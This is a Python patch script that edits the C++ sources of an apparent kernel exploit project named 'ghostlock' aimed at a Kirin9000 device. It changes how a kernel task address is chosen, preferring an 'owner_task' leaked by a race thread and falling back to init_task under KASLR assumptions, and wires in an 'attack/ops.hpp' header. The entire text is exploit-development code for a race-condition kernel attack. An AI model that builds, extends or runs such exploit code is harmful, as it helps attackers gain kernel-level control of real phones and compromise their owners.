p = r'E:\Kirin9000-43499\ghostlock-app\src\core\support\util.cpp'
s = open(p, encoding='utf-8').read()
old = """        /* GLK_INIT_IMAGE switches between the direct-map alias (delta 0
         * assumption) and the plain image address (KASLR-off assumption). */
        uint64_t waiter_task = std::getenv("GLK_INIT_IMAGE") != nullptr
                                   ? static_cast<uint64_t>(ghostlock::profile::init_task())
                                   : static_cast<uint64_t>(session::g_exploit_session.addresses.
                                         data_alias(ghostlock::profile::init_task()));"""
new = """        /* P1: prefer the real owner task leaked by the owner thread; fall back
         * to init_task (alias, then image address) when it is unavailable. */
        uint64_t waiter_task = static_cast<uint64_t>(
                session::g_exploit_session.race.owner_task.load());
        if (waiter_task == 0) {
            waiter_task = std::getenv("GLK_INIT_IMAGE") != nullptr
                              ? static_cast<uint64_t>(ghostlock::profile::init_task())
                              : static_cast<uint64_t>(session::g_exploit_session.addresses.
                                    data_alias(ghostlock::profile::init_task()));
        }"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)

# make sure threads.cpp can see attack::perf_find_task
p2 = r'E:\Kirin9000-43499\ghostlock-app\src\core\race\threads.cpp'
t = open(p2, encoding='utf-8').read()
if 'attack/ops.hpp' not in t:
    t = t.replace('#include "common.h"', '#include "common.h"\n#include "attack/ops.hpp"', 1)
    open(p2, 'w', encoding='utf-8', newline='\n').write(t)
print('util.cpp uses race.owner_task; threads.cpp includes attack/ops.hpp')
